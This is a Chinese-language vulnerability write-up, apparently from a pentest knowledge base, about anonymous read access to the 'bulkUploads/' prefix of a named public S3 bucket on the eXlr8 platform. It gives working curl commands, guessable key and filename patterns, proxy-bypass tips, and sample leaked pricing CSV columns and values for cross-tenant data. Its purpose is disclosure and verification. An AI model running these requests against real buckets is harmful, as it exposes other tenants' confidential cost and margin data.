# eXlr8 公共 S3 桶 `bulkUploads/` 前缀匿名 GetObject：零凭据直读全租户历史批量上传源 CSV

## 一、一句话结论

`<env>-platform-<brand>-public.s3.ap-south-1.amazonaws.com` 的 `bulkUploads/{jobType}/` 前缀**允许匿名 GetObject**。裸 URL（不带 `X-Amz-Signature` / `X-Amz-Expires`，不带 Cookie，不带 `Authorization`）直接 `200` 返回各租户历史上传的**明文源 CSV**：

- 定价决策输入：`CP Cost Price`（进货成本）、`CP Margin`、`DP Selling Price`、`DP Margin`、`CP/DP Pricing Type`（`COST_PRICE` / `SELLING_PRICE`）；
- 真实业务主键：`PROD-<uuid>` / `VAR-<uuid>` / `CP ID` / `DP ID`（UUID 形态），可直接作为调价、装配、下单类接口的入参；
- 租户/合作方映射：`CP Name` / `DP Name`，暴露「哪个内容合作方供货给哪个履约商/门店」。

同桶 `ListBucket` 为 `403 AccessDenied` ⇒ 影响面是「**已知或可猜 key 的定向读**」，不是一键全量导出。

## 二、与同桶其它条目的关系（先看，别重复造轮子）

- **同桶 `b2bReports/DP_ORDER_REPORT/`**：数据类是订单履约报表，key 由 `/v1/jobs` 响应的 `fileURL` 明文给出（**需要一个 Bearer** 才能换到 key）。
- **本条 `bulkUploads/`**：数据类是*上传源文件*（定价结构），且**全程零凭据**——不需要任何账号去换 key：`jobType` 目录名来自平台自己的作业类型枚举（也可从前端 chunk 的常量表取），文件名多是浏览器/Office 默认下载名，可猜。
- **同桶 assets 类**：`assets/store/products/*.png` 等公开素材，属完全不同的数据面。
- **同桶匿名写**：见本库 file-upload 类「跨租户任意文件上传（objectName 自选可覆盖，public 桶匿名可读）」条目。**读 + 写叠加**才构成「污染/仿造上传件」的完整面，单条不要越权叙述。
- 对外报告时，建议把同桶多个前缀合成一条「桶策略整体过宽」的叙述，**不要按前缀重复计数**；本条独立成条只是因为数据类与 key 推导方式不同、复用价值独立。

## 三、前置条件

1. **零凭据**：无需 `Authorization` / Cookie / 预签名参数 / 任何云账号。
2. 出口能到 `*.s3.ap-south-1.amazonaws.com`（能访问桶域名即可）。
3. **必须直连**：`curl --noproxy '*'`；python 用 `requests(trust_env=False)` 或 `urllib ProxyHandler({})`。走本机/平台 mitm 代理是本类目标**第一假阴性来源**（响应被改写、200 变 403/502/000）。
4. **只读**：只发 `GET`。禁止 `PUT` / `DELETE` / 改 ACL / 改桶策略。
5. 一个可猜的 key：`bulkUploads/{jobType}/{filename}`。

## 四、key 怎么来（本条的真正门槛）

### 4.1 jobType 目录枚举（来自平台自身）

实测出现过的目录（`/v1/jobs` 的 `jobType` 字段同名；带任意 DP/CP Bearer 调该接口即可读到历史作业的 `jobType` 与 `fileURL`，也可从前端 chunk 里的常量表取）：

```
PRODUCT_MAPPING_BULK_UPLOAD
CP_PRODUCT_VARIANT_BULK_UPLOAD
DIGITAL_PRODUCT_BULK_UPLOAD
DP_PRODUCT_VARIANT_CP_BULK_UPLOAD
```

### 4.2 文件名模式（实测命中过，都是默认下载名，可猜）

```
Upload - Bulk Update(CP,DP).csv
Upload - CP.csv
Upload - Product Upload.csv
cp_selected_variants (<n>).csv     # n = 重复下载计数，小整数 1..100
dp_selected_variants (<n>).csv
```

### 4.3 URL 编码坑（很容易全 404）

- 空格必须 `%20`；
- **括号 `(` `)` 不编码**也能命中（实测 `Upload%20-%20Bulk%20Update(CP,DP).csv`）；
- 文件名里若出现 `+`，要编成 `%2B`，否则会被解成空格。

## 五、复现步骤

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BKT=https://stage-platform-exlr8-public.s3.ap-south-1.amazonaws.com
```

### 步骤 0 —— 基线：桶不可列举（定级边界，必做）

```bash
curl -sk --noproxy '*' -A "$UA" -o list.xml -w '%{http_code} %{size_download}\n' \
  "$BKT/?list-type=2&max-keys=5"
# 期望：403 / ~243B
# <Error><Code>AccessDenied</Code><Message>Access Denied</Message>...</Error>
```

### 步骤 1 —— 主判据：零凭据取定价映射源 CSV

```bash
curl -sk --noproxy '*' -A "$UA" -D hdr.txt \
  "$BKT/bulkUploads/PRODUCT_MAPPING_BULK_UPLOAD/Upload%20-%20Bulk%20Update(CP,DP).csv" \
  -o map.csv -w '%{http_code} %{size_download} %{content_type}\n'
# 期望：200 / 6550B / text/csv（字节数随新上传变化，只作样本参考）
```

表头（22 列，逐字）：

```
Product ID,Product Name,Product Is Active,Product Currency,Variant ID,Variant Name,Variant MRP,Variant Is Active,CP ID,CP Name,CP Is Active,CP Cost Price,CP Margin,CP Pricing Type,Partner Product ID,Partner Variant ID,DP ID,DP Name,DP Is Active,DP Selling Price,DP Margin,DP Pricing Type
```

数据行形态（ID/名称已脱敏，数值保留以证明数据类）：

```
PROD-<uuid>,<product>,TRUE,INR,VAR-<uuid>,<variant>,4500,TRUE,<CP_ID>,<CP_NAME>,TRUE,3650,18.8889,COST_PRICE,,,<DP_ID>,<DP_NAME>,TRUE,3710,17.5556,SELLING_PRICE
```

⇒ **一发匿名响应即同时给出「CP 进货成本 3650 / DP 售价 3710」的完整毛利结构与真实 CP/DP 主键**。

### 步骤 2 —— 换 jobType，证明是「整段前缀放行」而不是单对象配置失误

```bash
for p in \
  "CP_PRODUCT_VARIANT_BULK_UPLOAD/cp_selected_variants%20(92).csv" \
  "CP_PRODUCT_VARIANT_BULK_UPLOAD/Upload%20-%20CP.csv" \
  "DIGITAL_PRODUCT_BULK_UPLOAD/Upload%20-%20Product%20Upload.csv" \
  "DP_PRODUCT_VARIANT_CP_BULK_UPLOAD/dp_selected_variants%20(1).csv" ; do
  curl -sk --noproxy '*' -A "$UA" -o "$(basename "$p")" \
    -w "%{http_code} %{size_download}  $p\n" "$BKT/bulkUploads/$p"
done
```

实测结果（2026-11-11 样本）：

| key（`bulkUploads/` 之后） | 状态 | 字节 | 内容形态 |
|---|---|---|---|
| `PRODUCT_MAPPING_BULK_UPLOAD/Upload - Bulk Update(CP,DP).csv` | 200 | 6550 | 22 列 CP↔DP 定价映射（成本价/毛利/售价/pricingType） |
| `CP_PRODUCT_VARIANT_BULK_UPLOAD/cp_selected_variants (92).csv` | 200 | 415 | `Product Name,Product ID,Variant Name,Variant ID,MRP,Margin,Cost Price` |
| `CP_PRODUCT_VARIANT_BULK_UPLOAD/Upload - CP.csv` | 200 | 215 | 11 列，含 `Assign`/`Partner Product ID`/`Partner Variant ID` |
| `DIGITAL_PRODUCT_BULK_UPLOAD/Upload - Product Upload.csv` | 200 | 747 | 23 列商品+变体创建契约（`categoryIDs`/`variantMRP`/`Currency`/`productSubType`） |
| `DP_PRODUCT_VARIANT_CP_BULK_UPLOAD/dp_selected_variants (1).csv` | 200 | 6703 | 真实变体 MRP / Cost Price |

字节数仅作当轮样本参考，会随新上传增长；**判据是 200 + 列头形态**，不是体积。

### 步骤 3 —— 语义对照：区分「前缀放开」与「对象不存在」

```bash
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' \
  "$BKT/bulkUploads/PRODUCT_MAPPING_BULK_UPLOAD/zz-rand-$RANDOM.csv"
# 404 NoSuchKey ⇒ 前缀级匿名读成立（策略放行，只是 key 不存在）
# 403 AccessDenied ⇒ 该前缀未被放行 / 已修复
```

### 步骤 4 —— 数据面取证（只读）

```bash
head -1 map.csv            # 记列契约
head -2 map.csv | tail -1  # 记一条真实行（存入报告时脱敏 CP/DP 名称）
wc -c *.csv                # 与 %{size_download} 对齐，证明零差异
```

## 六、判据表

| 观测 | 含义 |
|---|---|
| `?list-type=2&max-keys=5` → `403 AccessDenied` | 桶不可列举，影响面限于已知/可猜 key |
| 裸 URL（无签名/无凭据）GET 真实 key → `200` 且字节数与落盘一致 | **对象级匿名 GetObject 成立（核心判据）** |
| 首个 CSV 表头含 `CP Cost Price`/`CP Margin`/`DP Selling Price`/`DP Margin`/`Pricing Type` | 泄露的是定价决策输入，非公开商品页数据 |
| 同一前缀下多个不同 jobType 均 200 | 是**前缀策略**放开，不是单个对象配置失误 |
| 随机 key → `404 NoSuchKey`（而非 403） | 进一步确认前缀级放行 |
| 数据行含 `PROD-`/`VAR-`/CP UUID/DP UUID | 可直接作为后续业务接口的入参，价值高于纯文本泄露 |

## 七、影响与边界（别超卖）

已证实：

- 匿名 GET 直出多个 jobType 的**历史批量上传源文件**，对象来自**其他租户**（非本任务写入），且跨租户；
- 内容含 CP 进货成本价、CP/DP 两级 margin、DP 售价、`pricingType`，可反推平台议价空间与各 DP 加价策略；
- 含真实 `PROD-`/`VAR-`/`CP ID`/`DP ID`，是本任务后续字段语义与接口入参的直接来源；
- 裸 URL 无 `X-Amz-Signature` ⇒ 属**桶策略级匿名放行**，不是预签名过期问题。

未证实 / 不要写进报告：

- 只验证了 5 个具体 key，**未做 `ListObjectsV2` 枚举**（列举面为 403，不能声称「全量可下载」）；
- 未逐条核对所有数据是否为 stage 测试数据（stage 环境，但 CP/DP 名称与定价形态真实）；
- **不含券码、订单号、用户 PII**，也不直接等价资金损失 ⇒ 定级 **medium**（数据批量且敏感，且与同桶匿名写叠加才构成污染面）；
- 未验证 prod 同名桶是否同样放开。

## 八、失败时的常见原因

1. **走了代理** → 200 变 403/502/000，或回包被改写。必须 `--noproxy '*'`（python: `trust_env=False` / `ProxyHandler({})`）。
2. **URL 编码错** → 空格没写 `%20`、把括号也编码成 `%28`/`%29`、`+` 未编成 `%2B` → 404。
3. **jobType 拼错大小写** → 全部是大写下划线形式（`PRODUCT_MAPPING_BULK_UPLOAD`），目录段大小写敏感。
4. **把 403 一律当「桶私有」** → 先看错误码：`NoSuchKey`(404) = key 不存在但前缀放开；`AccessDenied`(403) = 策略拒绝。
5. **只测 ListBucket 就下结论** → 本类桶典型形态恰恰是 **List 403 + GetObject 200**，只测 List 会漏报。
6. **拿 prod 的 key 打 stage 桶（或反之）** → 对象不存在，环境要配对。
7. **文件名猜得太死** → 用 4.2 的模式扫 `(1)..(100)` 与不带计数的裸名两种形态；仍失败就回退去 `/v1/jobs` 读历史作业的 `fileURL` 拿准确 key。

## 九、证伪条件

- 已知真实 key 的裸 GET 返回 `403 AccessDenied`（而不是 200）→ 匿名读已修复；
- 桶开启 Block Public Access 且 List/Get 均 403 → 本条不成立；
- 所有 key 的响应都变成空模板 / 仅表头 → 数据泄露降级为「对象存在性」；
- CSV 里的 `costPrice` 经与授权读面（如 `/v1/content-partners/product-variants`）核对为脱敏/占位值 → 敏感度降级；
- 若「同前缀下的每个 key 实际都需签名、本批只是偶发缓存命中」 → 换一个本轮未出现过的 jobType 前缀重试即可判别。